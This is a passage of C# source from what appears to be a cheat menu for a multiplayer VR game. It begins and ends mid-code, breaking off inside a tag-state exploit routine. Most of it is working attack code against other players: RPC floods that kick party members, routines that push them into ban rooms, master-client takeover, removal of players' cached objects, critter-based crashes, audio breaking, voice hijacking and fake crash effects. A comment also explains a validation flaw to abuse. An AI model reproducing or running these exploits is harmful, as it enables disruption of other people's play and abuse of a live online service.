            object[] groupJoinSendData = new object[2];
            groupJoinSendData[0] = ManagerRegistry.PhotonNetworkController.shuffler;
            groupJoinSendData[1] = ManagerRegistry.PhotonNetworkController.keyStr;
            NetEventOptions netEventOptions = new NetEventOptions { TargetActors = new[] { player.ActorNumber } };

            RoomSystem.SendEvent(11, groupJoinSendData, netEventOptions, false);
        }
        public static IEnumerator ClearOverride()
        {
            yield return new WaitUntil(() => !Networking.InRoom);
            ViewSerialization.OverrideSerialization = null;

            wipeOverride = null;
        }

        public static void KickAllInParty()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty)
            {
                partyLastCode = PhotonNetwork.CurrentRoom.Name;
                waitForPlayerJoin = false;
                Libraries.Networking.Rooms.JoinRoom(Libraries.Networking.Rooms.RandomRoomName(), JoinType.ForceJoinWithParty);
                partyTime = Time.time + 0.25f;
                partyKickReconnecting = false;
                amountPartying = ManagerRegistry.FriendshipGroupDetection.myPartyMemberIDs.Count - 1;
                Notifications.SendFormat("purple", "PARTY", "Kicking " + amountPartying + " party members, please be patient..");
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not in a party.");
        }

        public static void PartyAntiBan()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty)
            {
                partyLastCode = PhotonNetwork.CurrentRoom.Name;
                waitForPlayerJoin = false;
                Libraries.Networking.Rooms.CreateRoom(Libraries.Networking.Rooms.RandomRoomName(), false, roomJoinType: JoinType.ForceJoinWithParty, isModded: true);
                partyTime = Time.time + 0.25f;
                partyKickReconnecting = false;
                amountPartying = ManagerRegistry.FriendshipGroupDetection.myPartyMemberIDs.Count - 1;
                Coroutines.instance.StartCoroutine(AntiBanRoomDelay());
                Notifications.SendFormat("purple", "PARTY", "Sending " + amountPartying + " party members to a modded lobby, please be patient..");
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not in a party.");
        }

        public static void BanAllInParty()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty)
            {
                partyLastCode = PhotonNetwork.CurrentRoom.Name;
                waitForPlayerJoin = true;
                Libraries.Networking.Rooms.JoinRoom(References.Computer.anywhereTwoWeek[Random.Range(0, References.Computer.anywhereTwoWeek.Length)], JoinType.ForceJoinWithParty);
                partyTime = Time.time + 0.25f;
                partyKickReconnecting = false;
                amountPartying = ManagerRegistry.FriendshipGroupDetection.myPartyMemberIDs.Count - 1;
                Notifications.SendFormat("purple", "PARTY", "Banning " + amountPartying + " party members, please be patient..");
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not in a party.");
        }
        public static IEnumerator PartyKickDelay(bool ban)
        {
            yield return new WaitForSeconds(0.25f);

            if (ban)
                BanAllInParty();
            else
                KickAllInParty();

            Coroutine thisCoroutine = partyKickDelayCoroutine;
            partyKickDelayCoroutine = null;

            Coroutines.instance.StopCoroutine(thisCoroutine);
        }
        public static void AutoPartyKick()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty && !previousInParty)
                partyKickDelayCoroutine ??= Coroutines.instance.StartCoroutine(PartyKickDelay(false));

            previousInParty = ManagerRegistry.FriendshipGroupDetection.IsInParty;
        }

        public static void AutoPartyBan()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty && !previousInParty)
                partyKickDelayCoroutine ??= Coroutines.instance.StartCoroutine(PartyKickDelay(true));

            previousInParty = ManagerRegistry.FriendshipGroupDetection.IsInParty;
        }
        public static void PartyBreakNetworkTriggers()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty && Time.time > breakDelay)
            {
                breakDelay = Time.time + 1f;
                ManagerRegistry.FriendshipGroupDetection.photonView.RPC("PartyMemberIsAboutToGroupJoin", RpcTarget.All, Array.Empty<object>());
            }
        }

        public static void PartyKickGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                    OptimizeEvents = true;

                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        if (lockTarget == null && ManagerRegistry.FriendshipGroupDetection.IsInMyGroup(gunTarget.GetPlayer().UserId))
                        {
                            for (int i = 0; i < 3970; i++)
                                ManagerRegistry.FriendshipGroupDetection.photonView.RPC("RequestPartyGameMode", gunTarget.GetPhotonPlayer(),
                                    new object[] { GameMode.gameModeKeyByName.Keys.ToArray()[Random.Range(0, GameMode.gameModeKeyByName.Keys.Count)] });

                            RPCProtection();
                        }

                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    OptimizeEvents = false;
                    if (gunLocked)
                        gunLocked = false;
                }
            });
        }

        public static void PartyKickAll()
        {
            ViewSerialization.OverrideSerialization = () => false;

            if (Time.time > kickDelay)
            {
                kickDelay = Time.time + 10f;
                for (int i = 0; i < 3950; i++)
                    ManagerRegistry.FriendshipGroupDetection.photonView.RPC
                    (
                        "RequestPartyGameMode",
                        new RaiseEventOptions
                        {
                            TargetActors =
                            ManagerRegistry.NetworkSystem.PlayerListOthers
                                .Where(plr => ManagerRegistry.FriendshipGroupDetection.IsInMyGroup(plr.UserId))
                                .Select(plr => plr.ActorNumber).ToArray()
                        },
                        new object[]
                        {
                            GameMode.gameModeKeyByName.Keys.ToArray()[Random.Range(0, GameMode.gameModeKeyByName.Keys.Count)]
                        }
                    );

                RPCProtection();
            }
        }

        public static void PartyKickAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (Vector3.Distance(vrrig.transform.position, References.LocalRig.transform.position) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                ViewSerialization.OverrideSerialization = () => false;
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    for (int i = 0; i < 3950; i++)
                        ManagerRegistry.FriendshipGroupDetection.photonView.RPC("RequestPartyGameMode", nearbyPlayer.GetPhotonPlayer(),
                            new object[] { GameMode.gameModeKeyByName.Keys.ToArray()[Random.Range(0, GameMode.gameModeKeyByName.Keys.Count)] });

                    RPCProtection();
                }
            }
            else
                OptimizeEvents = false;
        }

        public static void PartyKickOnTouch()
        {
            if (!Networking.InRoom) return;

            List<VRRig> touchedPlayers = new List<VRRig>();

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal())
                {
                    if (rig.IsBeingTouched())
                    {
                        touchedPlayers.Add(rig);
                    }
                }
            }

            if (touchedPlayers.Count > 0)
            {
                ViewSerialization.OverrideSerialization = () => false;
                foreach (VRRig rig in touchedPlayers)
                {
                    for (int i = 0; i < 3950; i++)
                        ManagerRegistry.FriendshipGroupDetection.photonView.RPC("RequestPartyGameMode", rig.GetPhotonPlayer(),
                            new object[] { GameMode.gameModeKeyByName.Keys.ToArray()[Random.Range(0, GameMode.gameModeKeyByName.Keys.Count)] });

                    RPCProtection();
                }
            }
            else
                OptimizeEvents = false;
        }
        public static void SetMasterClient(bool skip = false)
        {
            if (Networking.IsMasterClient)
                return;
            if (PhotonNetwork.PlayerList.Length > 5)
            {
                if (!skip)
                    Notifications.SendFormat("red", "ERROR", $"{PhotonNetwork.PlayerList.Length - 5} people must leave for this mod to work.");
                return;
            }
            if (Time.time > setMasterDelay)
            {
                PhotonNetwork.SetMasterClient(PhotonNetwork.LocalPlayer);
                setMasterDelay = Time.time + 5f;
            }
        }

        public static void SetMasterClientGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > setMasterDelay)
                {
                    PhotonNetwork.SetMasterClient(NetPlayerToPlayer(GetPlayerFromVRRig(lockTarget)));
                    setMasterDelay = Time.time + 5f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void SetRoomStatus(bool status)
        {
            Dictionary<byte, object> dictionary = new Dictionary<byte, object>
            {
                { OperationCode.GetProperties, new Hashtable { { GamePropertyKey.IsOpen, status }, { GamePropertyKey.IsVisible, status }, { GamePropertyKey.MaxPlayers, status ? 0 : ManagerRegistry.PhotonNetworkController.currentJoinTrigger.GetRoomSize(SubscriptionManager.IsLocalSubscribed()) } } },
                { OperationCode.AuthenticateOnce, null }
            };

            PhotonNetwork.CurrentRoom.LoadBalancingClient.LoadBalancingPeer.SendOperation(
                OperationCode.SetProperties,
                dictionary,
                SendOptions.SendReliable
            );
            ManagerRegistry.GorillaScoreboardTotalUpdater.UpdateActiveScoreboards();
        }

        public static void DestroyGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                DestroyPlayer(NetPlayerToPlayer(GetPlayerFromVRRig(gunTarget)));
                destroyDelay = Time.time + 0.5f;
            }, new GunLibrary.GunSettings { when = () => Time.time > destroyDelay });
        }

        public static void DestroyAll()
        {
            foreach (Player player in PhotonNetwork.PlayerListOthers)
                DestroyPlayer(player);
        }

        public static void DestroyAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (Vector3.Distance(vrrig.transform.position, References.LocalRig.transform.position) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    DestroyPlayer(NetPlayerToPlayer(GetPlayerFromVRRig(nearbyPlayer)));
                }
            }
        }

        public static void DestroyOnTouch()
        {
            if (!Networking.InRoom) return;

            List<VRRig> touchedPlayers = new List<VRRig>();

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal())
                {
                    if (rig.IsBeingTouched())
                    {
                        touchedPlayers.Add(rig);
                    }
                }
            }

            if (touchedPlayers.Count > 0)
            {
                foreach (VRRig rig in touchedPlayers)
                {
                    DestroyPlayer(NetPlayerToPlayer(rig.GetPlayer()));
                }
            }
        }

        public static void DestroyPlayer(NetPlayer player) =>
            PhotonNetwork.OpRemoveCompleteCacheOfPlayer(player.ActorNumber);

        public static void SetStatus(RoomSystem.StatusEffects state, RaiseEventOptions reo)
        {
            if (!Networking.IsMasterClient)
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
            else
            {
                object[] statusSendData = new object[1];
                statusSendData[0] = (int)state;
                object[] sendEventData = new object[3];
                sendEventData[0] = ManagerRegistry.NetworkSystem.ServerTimestamp;
                sendEventData[1] = (byte)2;
                sendEventData[2] = statusSendData;
                PhotonNetwork.RaiseEvent(Constants.Network.ROOM_SYSTEM, sendEventData, reo, SendOptions.SendUnreliable);
            }
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void BreakAudioGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                {
                    References.MyRigView?.SendRPC("RPC_PlayHandTap", lockTarget.GetPlayer(), 111, false, 0.1f);
                    RPCProtection();
                }
                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void BreakAudioAll()
        {
            if (rightTrigger > 0.5f)
            {
                References.MyRigView?.SendRPC("RPC_PlayHandTap", RpcTarget.Others, 111, false, 0.1f);
            }
        }

        #region Player-target gun variants
        // One-shot versions of the gun mods that act on a specific player, used by the Players tab.

        public static void StumpKickPlayer(NetPlayer player)
        {
            if (!References.Computer.friendJoinCollider.playerIDsCurrentlyTouching.Contains(player.UserId))
            {
                Notifications.SendFormat("red", "ERROR", "The player must be in stump.");
                return;
            }

            if (!ManagerRegistry.NetworkSystem.SessionIsPrivate)
            {
                Notifications.SendFormat("red", "ERROR", "You must be in a private room.");
                return;
            }

            Coroutines.instance.StartCoroutine(StumpKickDelay(() =>
            {
                ManagerRegistry.PhotonNetworkController.shuffler = Random.Range(0, 99).ToString().PadLeft(2, '0') + Random.Range(0, 99999999).ToString().PadLeft(8, '0');
                ManagerRegistry.PhotonNetworkController.keyStr = Random.Range(0, 99999999).ToString().PadLeft(8, '0');

                NearbyFollowCommand(References.Computer.friendJoinCollider, NetPlayerToPlayer(player));
                RPCProtection();
            }, () =>
            {
                CreateKickRoom();
            }));
        }

        public static void ElevatorKickPlayer(NetPlayer player)
        {
            if (PhotonNetwork.IsMasterClient)
                SendTimedRPC(ManagerRegistry.GRElevatorManager.photonView, -750, "RemoteActivateTeleport", new RaiseEventOptions { TargetActors = new[] { player.ActorNumber } }, (int)ManagerRegistry.GRElevatorManager.currentLocation, 3, GRElevatorManager.LowestActorNumberInElevator());
            else
                ManagerRegistry.GRElevatorManager.SendRPC("RemoteElevatorButtonPress", RpcTarget.MasterClient, new[] { 3, (int)ManagerRegistry.GRElevatorManager.currentLocation });

            RPCProtection();
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void BreakAudioPlayer(NetPlayer target)
        {
            References.MyRigView?.SendRPC("RPC_PlayHandTap", target, 111, false, 0.1f);
            RPCProtection();
        }

        public static void SetMasterClientPlayer(NetPlayer target)
        {
            if (Time.time > setMasterDelay)
            {
                PhotonNetwork.SetMasterClient(NetPlayerToPlayer(target));
                setMasterDelay = Time.time + 5f;
            }
        }

        public static void FakeKickPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            Coroutines.instance.StartCoroutine(FakeLeaveRoutine(rig, target));
        }

        public static void FakeCrashPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            Coroutines.instance.StartCoroutine(FakeCrashRoutine(rig, target));
        }

        public static void FakeFreezePlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            Coroutines.instance.StartCoroutine(FakeFreezeRoutine(rig, target));
        }

        public static void GuardianGrabPlayer(NetPlayer target)
        {
            if (!IsGuardian(Networking.LocalPlayer))
            {
                Notifications.SendFormat("red", "ERROR", "You must be guardian.");
                return;
            }

            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            GetNetworkViewFromVRRig(rig).SendRPC("GrabbedByPlayer", RpcTarget.Others, true, false, false);
            RPCProtection();
        }

        public static void GuardianReleasePlayer(NetPlayer target)
        {
            if (!IsGuardian(Networking.LocalPlayer))
            {
                Notifications.SendFormat("red", "ERROR", "You must be guardian.");
                return;
            }

            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            GetNetworkViewFromVRRig(rig).SendRPC("DroppedByPlayer", RpcTarget.Others, new Vector3(0f, 0f, 0f));
            RPCProtection();
        }

        public static void GuardianFlingPlayer(NetPlayer target)
        {
            SetVelocityPlayer(target, new Vector3(0f, 19.9f, 0f));
            RPCProtection();
        }

        public static void GuardianSpazPlayer(NetPlayer target)
        {
            SetVelocityPlayer(target, RandomVector3(50f));
            RPCProtection();
        }

        public static void GuardianPhysicalFreezePlayer(NetPlayer target)
        {
            SetVelocityPlayer(target, Vector3.zero);
            RPCProtection();
        }

        public static void CritterCrashPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            CritterTryCrashTarget(rig);
        }
        #endregion

        private static float snowballOverloadDelay;

        public static void EffectOverload()
        {
            if (Time.time < snowballOverloadDelay)
                return;

            snowballOverloadDelay = Time.time + 0.05f;

            Projectile.SendProjectile(
                ThrowableProjectiles.GetPreferredProjectileEntry(),
                References.LocalRig.transform.position + Vector3.up,
                new Vector3(UnityEngine.Random.Range(-15f, 15f), UnityEngine.Random.Range(10f, 20f), UnityEngine.Random.Range(-15f, 15f))
            );
        }

        public static void SnowballSpamOff() =>
            snowballOverloadDelay = 0f;

















        public static void InstantParty()
        {
            if (Time.time > Fun.instantPartyDelay)
            {
                Fun.instantPartyDelay = Time.time + 0.1f;

                ManagerRegistry.FriendshipGroupDetection.suppressPartyCreationUntilTimestamp = 0f;
                ManagerRegistry.FriendshipGroupDetection.groupCreateAfterTimestamp = 0f;

                List<int> provisionalMembers = ManagerRegistry.FriendshipGroupDetection.playersInProvisionalGroup;

                if (provisionalMembers.Count > 0)
                {
                    Color targetColor = GTColor.RandomHSV(ManagerRegistry.FriendshipGroupDetection.braceletRandomColorHSVRanges);
                    ManagerRegistry.FriendshipGroupDetection.myBraceletColor = targetColor;

                    List<int> members = new List<int> { PhotonNetwork.LocalPlayer.ActorNumber };
                    members.AddRange(from player in PhotonNetwork.PlayerListOthers where ManagerRegistry.FriendshipGroupDetection.IsInMyGroup(player.UserId) || provisionalMembers.Contains(player.ActorNumber) select player.ActorNumber);
                    ManagerRegistry.FriendshipGroupDetection.SendPartyFormedRPC(FriendshipGroupDetection.PackColor(targetColor), members.ToArray(), false);
                    RPCProtection();
                }
            }
        }

        public static void KickToSpecificRoom()
        {
            if (Time.time < timeMenuStarted + 5f)
                return;

            Prompt("What would you like the room code to be?", true, ("Done", () => Overpowered.specificRoom = keyboardInput.ToUpper()), ("Cancel", () => Manager.Toggle("Kick to Specific Room")));
        }
        public static void VoiceHijackGun()
        {
            iiMenu.Modules.Classes.GunLibrary.Target(lockTarget =>
            {
                ManagerRegistry.NetworkSystem.VoiceConnection.PrimaryRecorder.UserData = lockTarget.GetPhotonView().ViewID;
                ManagerRegistry.NetworkSystem.VoiceConnection.PrimaryRecorder.RestartRecording(true);
            }, new iiMenu.Modules.Classes.GunLibrary.GunSettings { locks = true });
        }
        public static void DisableVoiceHijack()
        {
            ManagerRegistry.NetworkSystem.VoiceConnection.PrimaryRecorder.UserData = null;
            ManagerRegistry.NetworkSystem.VoiceConnection.PrimaryRecorder.RestartRecording(true);
        }
        public static IEnumerator RopeEnableRig()
        {
            yield return new WaitForSeconds(0.3f);
            References.LocalRig.enabled = true;
        }

        private static readonly Vector3 oblivionPosition = new Vector3(99999f, 99999f, 99999f);
        private static readonly HashSet<NetPlayer> fakeLeftPlayers = new HashSet<NetPlayer>();

        private static void MuteLocally(NetPlayer player)
        {
            foreach (var line in GorillaScoreboardTotalUpdater.allScoreboardLines.Where(line => line.linePlayer == player))
            {
                line.muteButton.isOn = true;
                line.PressButton(true, GorillaPlayerLineButton.ButtonType.Mute);
            }
        }

        private static void HideFromLeaderboardLocally(NetPlayer player)
        {
            foreach (var line in GorillaScoreboardTotalUpdater.allScoreboardLines.Where(line => line.linePlayer == player))
                line.playerNameVisible = "";
        }

        private static IEnumerator FakeLeaveRoutine(VRRig rig, NetPlayer player)
        {
            yield return new WaitForSeconds(UnityEngine.Random.Range(0.2f, 0.3f));

            Notifications.SendFormat("red", "LEAVE", $"Name: {player.NickName}");
            fakeLeftPlayers.Add(player);
            MuteLocally(player);

            while (Players.ActiveRigs.Contains(rig))
            {
                HideFromLeaderboardLocally(player);
                rig.transform.position = oblivionPosition;
                yield return null;
            }

            fakeLeftPlayers.Remove(player);
        }

        private static float fakeGunDelay;
        public static void FakeKickGun()
        {
            GunLibrary.Target((gunTarget) =>
            {
                if (Time.time < fakeGunDelay)
                    return;
                fakeGunDelay = Time.time + 0.5f;

                Coroutines.instance.StartCoroutine(FakeLeaveRoutine(gunTarget, GetPlayerFromVRRig(gunTarget)));
            });
        }

        public static void FakeKickAll()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.isLocal).ToList())
                Coroutines.instance.StartCoroutine(FakeLeaveRoutine(rig, GetPlayerFromVRRig(rig)));
        }

        private static IEnumerator FakeCrashRoutine(VRRig rig, NetPlayer player)
        {
            RigSerialization.skippedRigs.Add(rig);

            yield return new WaitForSeconds(0.5f);
            MuteLocally(player);

            yield return new WaitForSeconds(15f);

            yield return FakeLeaveRoutine(rig, player);
            RigSerialization.skippedRigs.Remove(rig);
        }

        public static void FakeCrashGun()
        {
            GunLibrary.Target((gunTarget) =>
            {
                if (Time.time < fakeGunDelay)
                    return;
                fakeGunDelay = Time.time + 0.5f;

                Coroutines.instance.StartCoroutine(FakeCrashRoutine(gunTarget, GetPlayerFromVRRig(gunTarget)));
            });
        }

        public static void FakeCrashAll()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.isLocal).ToList())
                Coroutines.instance.StartCoroutine(FakeCrashRoutine(rig, GetPlayerFromVRRig(rig)));
        }

        private static IEnumerator FakeFreezeRoutine(VRRig rig, NetPlayer player)
        {
            RigSerialization.skippedRigs.Add(rig);

            yield return new WaitForSeconds(0.5f);
            MuteLocally(player);
        }

        public static void FakeFreezeGun()
        {
            GunLibrary.Target((gunTarget) =>
            {
                if (Time.time < fakeGunDelay)
                    return;
                fakeGunDelay = Time.time + 0.5f;

                Coroutines.instance.StartCoroutine(FakeFreezeRoutine(gunTarget, GetPlayerFromVRRig(gunTarget)));
            });
        }

        public static void FakeFreezeAll()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.isLocal).ToList())
                Coroutines.instance.StartCoroutine(FakeFreezeRoutine(rig, GetPlayerFromVRRig(rig)));
        }

        public static void DisableFakeFreeze() =>
            RigSerialization.skippedRigs.Clear();

        private static bool crittersRepeatActive;
        private static float crashGunDelay;
        private static float crashAuraDelay;
        private static float crashTouchDelay;

        public static void CrittersFreeze()
        {
            if (!Networking.InRoom)
            {
                Notifications.SendFormat("red", "ERROR", "You are not in a room.", 4000);
                return;
            }
            if (crittersRepeatActive) return;

            CrittersManager instance = ManagerRegistry.CrittersManager;
            if (instance == null || instance.guard == null)
            {
                Notifications.SendFormat("yellow", "CRITTERS", "This map has no critters.", 4000);
                return;
            }
            if (instance.guard.currentOwner == null || instance.guard.currentOwner.IsLocal)
            {
                Notifications.SendFormat("yellow", "CRITTERS", "You already own the critters.", 4000);
                return;
            }

            crittersRepeatActive = true;
            Notifications.SendFormat("green", "CRITTERS", "Freezing " + instance.guard.currentOwner.NickName + "...", 3000);
            Coroutines.instance.StartCoroutine(CrittersFreezeRoutine());
        }

        private static IEnumerator CrittersFreezeRoutine()
        {
            int hits = 0;
            float end = Time.time + 30f;
            while (crittersRepeatActive && PhotonNetwork.InRoom && Time.time < end)
            {
                CrittersManager instance = ManagerRegistry.CrittersManager;
                if (instance == null || instance.guard == null) break;

                NetPlayer owner = instance.guard.currentOwner;
                if (owner != null && !owner.IsLocal)
                {
                    if (TryFreezeCrittersAuthority(false)) hits++;
                }
                else if (owner != null && owner.IsLocal)
                    break;

                yield return new WaitForSeconds(0.15f);
            }
            crittersRepeatActive = false;
            if (hits > 0)
                Notifications.SendFormat("green", "CRITTERS", "Froze the critters owner " + hits + " times.", 3000);
            else
                Notifications.SendFormat("yellow", "CRITTERS", "Freeze stopped: no remote critters owner.", 4000);
        }

        public static void CritterCrashLobby()
        {
            if (!Networking.InRoom || !Networking.IsMasterClient) return;
            CrittersManager instance = ManagerRegistry.CrittersManager;
            if (instance == null || instance.guard == null) return;
            CrittersActor critter = null;
            float closestDistance = float.MaxValue;
            CrittersActor[] allType = GetAllType<CrittersActor>();
            foreach (CrittersActor other in allType)
            {
                if (other && other.crittersActorType != CrittersActor.CrittersActorType.Grabber && other.parentActorId == -1)
                {
                    float distance = Vector3.Distance(other.transform.position, References.LocalRig.transform.position);
                    if (distance < closestDistance)
                    {
                        closestDistance = distance;
                        critter = other;
                    }
                }
            }
            if (critter == null) return;
            FireCrashLobby(instance, critter.actorId);
            RPCProtection();
            Coroutines.instance.StartCoroutine(CrashLobbyRoutine(critter.actorId));
        }

        private static int FireCrashLobby(CrittersManager manager, int actorId)
        {
            int num = 0;
            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (rig && !rig.IsLocal())
                {
                    NetPlayer player = GetPlayerFromVRRig(rig);
                    if (player != null && !player.IsLocal)
                    {
                        manager.guard.TransferOwnership(player);
                        manager.SendRPC("RemoteCrittersActorGrabbedby", player, actorId, actorId, Quaternion.identity, Vector3.zero, false);
                        manager.SendRPC("RemoteCritterActorReleased", player, actorId, false, Quaternion.identity, Vector3.zero, Vector3.zero, Vector3.zero);
                        num++;
                    }
                }
            }
            return num;
        }

        private static IEnumerator CrashLobbyRoutine(int actorId)
        {
            yield return new WaitForSeconds(0.35f);
            if (PhotonNetwork.InRoom && Networking.IsMasterClient)
            {
                CrittersManager manager = ManagerRegistry.CrittersManager;
                if (manager != null && manager.guard != null)
                {
                    FireCrashLobby(manager, actorId);
                    RPCProtection();
                }
            }
        }

        public static void CritterCrashGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null && Time.time > crashGunDelay)
                {
                    crashGunDelay = Time.time + 0.4f;
                    CritterTryCrashTarget(lockTarget);
                }
                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal() && gunTarget != lockTarget)
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                        gunLocked = false;
                }
            });
        }

        public static void CritterCrashAura()
        {
            if (!Networking.InRoom) return;
            if (Time.time < crashAuraDelay) return;
            crashAuraDelay = Time.time + 0.4f;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (rig.IsLocal()) continue;
                if (Vector3.Distance(rig.transform.position, References.LocalRig.transform.position) < 4)
                    CritterTryCrashTarget(rig);
            }
        }

        public static void CritterCrashOnTouch()
        {
            if (!Networking.InRoom) return;
            if (Time.time < crashTouchDelay) return;
            crashTouchDelay = Time.time + 0.4f;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (rig.IsLocal()) continue;
                if (rig.IsBeingTouched())
                    CritterTryCrashTarget(rig);
            }
        }

        private static void CritterTryCrashTarget(VRRig target)
        {
            if (!Networking.IsMasterClient) return;
            CrittersManager instance = ManagerRegistry.CrittersManager;
            if (instance == null || instance.guard == null) return;
            NetPlayer player = GetPlayerFromVRRig(target);
            if (player == null || player.IsLocal) return;
            CrittersActor critter = null;
            float closestDistance = float.MaxValue;
            CrittersActor[] allType = GetAllType<CrittersActor>();
            foreach (CrittersActor other in allType)
            {
                if (other && other.crittersActorType != CrittersActor.CrittersActorType.Grabber && other.parentActorId == -1)
                {
                    float distance = Vector3.Distance(other.transform.position, target.transform.position);
                    if (distance < closestDistance)
                    {
                        closestDistance = distance;
                        critter = other;
                    }
                }
            }
            if (critter == null) return;
            instance.guard.TransferOwnership(player);
            instance.SendRPC("RemoteCrittersActorGrabbedby", player, critter.actorId, critter.actorId, Quaternion.identity, Vector3.zero, false);
            instance.SendRPC("RemoteCritterActorReleased", player, critter.actorId, false, Quaternion.identity, Vector3.zero, Vector3.zero, Vector3.zero);
            RPCProtection();
        }

        private static bool TryFreezeCrittersAuthority(bool notify)
        {
            CrittersManager instance = ManagerRegistry.CrittersManager;
            if (instance == null || instance.guard == null) return false;
            NetPlayer currentOwner = instance.guard.currentOwner;
            if (currentOwner == null || currentOwner.IsLocal) return false;

            CrittersActor[] allType = GetAllType<CrittersActor>();
            CrittersActor critter = null;
            CrittersActor other = null;
            int otherId = 0;
            CrittersActor fallback = null;
            float closestDistance = float.MaxValue;
            foreach (CrittersActor first in allType)
            {
                if (!first || first.crittersActorType == CrittersActor.CrittersActorType.Grabber || first.parentActorId != -1) continue;
                fallback ??= first;
                foreach (CrittersActor second in allType)
                {
                    if (second != first && second && second.crittersActorType != CrittersActor.CrittersActorType.Grabber && second.parentActorId == -1)
                    {
                        float distance = Vector3.Distance(first.transform.position, second.transform.position);
                        if (distance < closestDistance)
                        {
                            closestDistance = distance;
                            critter = first;
                            other = second;
                            otherId = second.actorId;
                        }
                    }
                }
            }

            if (critter == null)
            {
                if (fallback == null || allType == null) return false;
                CrittersGrabber localGrabber = GetAllType<CrittersGrabber>().FirstOrDefault(grabber => grabber != null && grabber.isLeft && grabber.rigPlayerId == PhotonNetwork.LocalPlayer.ActorNumber);
                if (localGrabber == null) return false;
                critter = fallback;
                otherId = localGrabber.actorId;
            }

            instance.SendRPC("RemoteCrittersActorGrabbedby", currentOwner, critter.actorId, otherId, Quaternion.identity, Vector3.zero, false);
            if (other != null)
                instance.SendRPC("RemoteCrittersActorGrabbedby", currentOwner, other.actorId, critter.actorId, Quaternion.identity, Vector3.zero, false);
            instance.SendRPC("RemoteCritterActorReleased", currentOwner, critter.actorId, false, Quaternion.identity, Vector3.zero, Vector3.zero, Vector3.zero);
            if (other != null)
                instance.SendRPC("RemoteCritterActorReleased", currentOwner, other.actorId, false, Quaternion.identity, Vector3.zero, Vector3.zero, Vector3.zero);
            RPCProtection();
            return true;
        }
        #endregion

        #region Exploit: Tag State Corruption (RPC_ReportTag pre-validation SetTaggedBy)

        private static float tagStateDelay;

        /// <summary>
        /// RPC_ReportTag calls taggedRig.SetTaggedBy(taggingRig) on the
        /// master client before any tag validation (mode, distance,
        /// cooldown) runs. Distance-fail only reports; the taggedById
        /// write on the master's rig copy has already happened.
        /// Works from any client; master's copy of the target rig now
        /// believes you tagged them last.
        /// </summary>
        private static void SendTagState(VRRig target)
        {
            if (!Networking.InRoom || target == null)
                return;

            GameModeSerializer handler = GameMode.ActiveNetworkHandler;
            if (handler == null)
                return;

            // Payload is the tagged player's actor number; info.Sender
            // (us) becomes the tagging player in SetTaggedBy. bool
            // overload targets others; master receives the report.
